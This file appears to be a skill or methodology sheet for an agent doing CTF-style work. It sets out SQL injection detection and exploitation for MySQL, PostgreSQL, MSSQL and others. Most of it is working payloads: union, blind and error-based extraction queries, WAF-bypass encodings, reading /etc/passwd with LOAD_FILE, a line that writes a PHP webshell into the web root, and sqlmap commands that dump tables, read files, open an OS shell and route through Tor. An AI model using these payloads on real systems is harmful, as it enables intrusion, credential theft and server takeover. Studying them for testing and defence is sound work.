---
name: sqli
description: SQL Injection detection and exploitation methodology. Covers error-based, union-based, blind (boolean/time-based), and out-of-band SQLI techniques for MySQL, PostgreSQL, SQLite, MSSQL, and Oracle.
---

# SQL Injection

## Detection

Test every user-controlled input point: URL parameters, POST body fields, cookies, HTTP headers (User-Agent, Referer, X-Forwarded-For).

### Initial Probes

1. **Single quote test**: append `'` to parameter. Look for SQL errors, changed behavior, or 500 responses.
2. **Boolean conditions**: compare `?id=1 AND 1=1` (true) vs `?id=1 AND 1=2` (false). Different responses suggest injection.
3. **Math evaluation**: `?id=1+0` should match `?id=1`. If `?id=1-0` differs from `?id=2-1`, the parameter may be evaluated as SQL.
4. **Time-based**: `?id=1; SELECT SLEEP(5)--` (MySQL), `; WAITFOR DELAY '0:0:5'--` (MSSQL), `; SELECT pg_sleep(5)--` (PostgreSQL).

## Union-Based Extraction

Determine column count first:

```
ORDER BY 1--    (increment until error)
UNION SELECT NULL--
UNION SELECT NULL,NULL--
UNION SELECT NULL,NULL,NULL--
```

Find visible columns by replacing NULLs with strings or numbers one at a time.

### Data Extraction Queries

```sql
-- MySQL: database info
UNION SELECT schema_name FROM information_schema.schemata
UNION SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE()
UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'

-- Read file (MySQL, FILE privilege)
UNION SELECT LOAD_FILE('/etc/passwd')

-- Write webshell (MySQL)
UNION SELECT '<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/html/shell.php'

-- PostgreSQL
UNION SELECT datname FROM pg_database
UNION SELECT tablename FROM pg_tables WHERE schemaname='public'

-- MSSQL
UNION SELECT name FROM sys.databases
UNION SELECT table_name FROM information_schema.tables
```

## Blind SQL Injection

### Boolean-Based

Iterate character by character:

```
?id=1 AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'
?id=1 AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>90
```

Binary search each character position. Use > and < comparisons to halve the search space.

### Time-Based

```
-- MySQL
?id=1 AND IF(SUBSTRING(database(),1,1)='a',SLEEP(3),0)

-- MSSQL
?id=1; IF(SUBSTRING(DB_NAME(),1,1)='a') WAITFOR DELAY '0:0:3'--

-- PostgreSQL
?id=1; SELECT CASE WHEN SUBSTRING(current_database(),1,1)='a' THEN pg_sleep(3) ELSE pg_sleep(0) END--
```

## Error-Based Extraction

Leverage verbose error messages:

```
-- MySQL (up to 5.6)
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT user()),0x7e))--
AND UPDATEXML(1,CONCAT(0x7e,(SELECT database()),0x7e),1)--

-- MSSQL
CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))
CAST((SELECT DB_NAME()) AS int)

-- PostgreSQL
CAST((SELECT current_database()) AS int)
```

## WAF and Filter Bypass

### Comment-Based

```
SEL/**/ECT, UN/**/ION, AN/**/D
uni%0Aon sel%0Aect
```

### Encoding

```
%27  (URL-encoded single quote)
%2527 (double URL-encoding)
0x27 (hex)
CHAR(39) (MySQL function)
```

### No Spaces

```
/**/   (inline comment as space)
%09    (tab)
%0a    (newline)
%0b    (vertical tab)
%0c    (form feed)
```

### No Quotes

```
-- Use hex for string comparison
WHERE table_name=0x7573657273  -- 'users' in hex
-- Use CHAR()
WHERE table_name=CHAR(117,115,101,114,115)
```

## sqlmap Quick Reference

```bash
# Basic detection
sqlmap -u "http://target/page?id=1" --batch

# Specific technique
sqlmap -u "http://target/page?id=1" --technique=U  # Union only
sqlmap -u "http://target/page?id=1" --technique=B  # Blind only

# Enumerate databases
sqlmap -u "http://target/page?id=1" --dbs

# Dump table
sqlmap -u "http://target/page?id=1" -D dbname -T users --dump

# POST data
sqlmap -u "http://target/login" --data="user=admin&pass=test" -p user

# With cookies
sqlmap -u "http://target/page?id=1" --cookie="session=abc123"

# Read file
sqlmap -u "http://target/page?id=1" --file-read="/etc/passwd"

# OS shell
sqlmap -u "http://target/page?id=1" --os-shell

# Tor routing
sqlmap -u "http://target/page?id=1" --tor --tor-type=SOCKS5
```

## CTF Flag Locations

Check these in order:

1. Database tables named `flag`, `flags`, `secret`, `hidden`
2. Columns named `flag`, `value`, `secret` in any table
3. Filesystem: `LOAD_FILE('/flag')`, `LOAD_FILE('/flag.txt')`, `LOAD_FILE('/var/lib/mysql/flag')`
4. Environment variables via `LOAD_FILE('/proc/self/environ')` or `@@datadir` path traversal
5. Other databases: `SHOW DATABASES`, check non-default schemas
